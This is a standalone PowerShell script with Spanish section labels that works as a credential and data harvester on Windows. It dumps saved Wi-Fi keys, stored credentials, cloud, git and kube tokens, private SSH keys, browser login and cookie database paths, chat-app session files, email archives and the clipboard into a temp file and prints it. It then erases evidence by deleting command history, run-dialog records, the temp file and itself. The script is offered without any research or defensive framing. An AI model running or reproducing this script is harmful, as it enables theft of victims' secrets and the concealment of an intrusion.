$ErrorActionPreference='SilentlyContinue'; $ProgressPreference='SilentlyContinue'
Set-PSReadLineOption -HistorySaveStyle SaveNothing
try{$r=$Host.UI.RawUI;$b=$r.BufferSize;$b.Height=9999;$r.BufferSize=$b}catch{}
$T="$env:TEMP\s1.txt"
function H($t){ "`n===== $t =====" | Out-File $T -Append -Encoding UTF8 }
function X($c){ & $c 2>&1 | Out-File $T -Append -Encoding UTF8 }

try{
"### $env:COMPUTERNAME | $env:USERNAME | $(Get-Date -f s)" | Out-File $T -Encoding UTF8
H 'IDENTIDAD';      X { whoami /all }; X { whoami /priv }
H 'SISTEMA'
X { Get-CimInstance Win32_OperatingSystem | fl Caption,BuildNumber,InstallDate,LastBootUpTime }
X { Get-CimInstance Win32_ComputerSystem | fl Manufacturer,Model,Domain,UserName }
X { Get-CimInstance Win32_BIOS | fl SerialNumber,Version }
X { systeminfo }; X { wmic qfe list brief }
H 'RED'
X { ipconfig /all }; X { arp -a }; X { Get-NetRoute | ft -auto }
X { ipconfig /displaydns }; X { Get-NetTCPConnection -State Established | ft -auto }
H 'WIFI'
(netsh wlan show profiles) -match 'usuarios|All User' | % {
  $n=($_ -split ':')[1].Trim(); netsh wlan show profile name="$n" key=clear
} | Out-File $T -Append -Encoding UTF8
H 'CREDENCIALES SISTEMA'
X { cmdkey /list }; X { Get-Content "$env:APPDATA\FileZilla\recentservers.xml" }
X { Get-Content "$env:APPDATA\WinSCP.ini" }
H 'CLAVES Y TOKENS'
foreach($p in '.aws\credentials','.docker\config.json','.npmrc','.git-credentials','.gitconfig','.kube\config','.netrc','_netrc','.azure\accessTokens.json'){
  X { Get-Content "$env:USERPROFILE\$p" }
}
Get-ChildItem "$env:USERPROFILE\.ssh" -Exclude *.pub | % { "--- $($.Name)" | Out-File $T -Append; Get-Content $.FullName | Out-File $T -Append }
H 'APPS CON SESION'
foreach($d in 'Discord','Slack','Microsoft\Teams','Code','Telegram Desktop'){
  Get-ChildItem "$env:APPDATA\$d","$env:LOCALAPPDATA\$d" -Recurse -Include '.json','.ldb' -EA 0 | select -First 30 FullName | Out-File $T -Append
}
H 'HISTORIAL Y FICHEROS'
X { Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" }
X { Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" | select FullName,Length,LastWriteTime }
H 'CORREO'
X { Get-ChildItem "$env:LOCALAPPDATA\Microsoft\Outlook","$env:APPDATA\Microsoft\Outlook" -Recurse -Include '.ost','.pst' }
H 'SOFTWARE Y ARRANQUE'
X { Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\','HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\' | select DisplayName,Publisher }
X { Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' }
H 'BASES DE NAVEGADOR (rutas)'
foreach($b in 'Google\Chrome\User Data\Default','Microsoft\Edge\User Data\Default'){
  X { Get-ChildItem "$env:LOCALAPPDATA\$b" -Include 'Login Data','Cookies','History','Web Data' }
}
X { Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Recurse -Include 'logins.json','key4.db' }
H 'CLIPBOARD';  X { Get-Clipboard }

Get-Content $T
"`n--- FIN ---"
}
finally{
Clear-History
Remove-Item $T -Force
Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU' -Name * -Force
Remove-Item "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Force
Set-Clipboard $null
Remove-Item $PSCommandPath -Force
}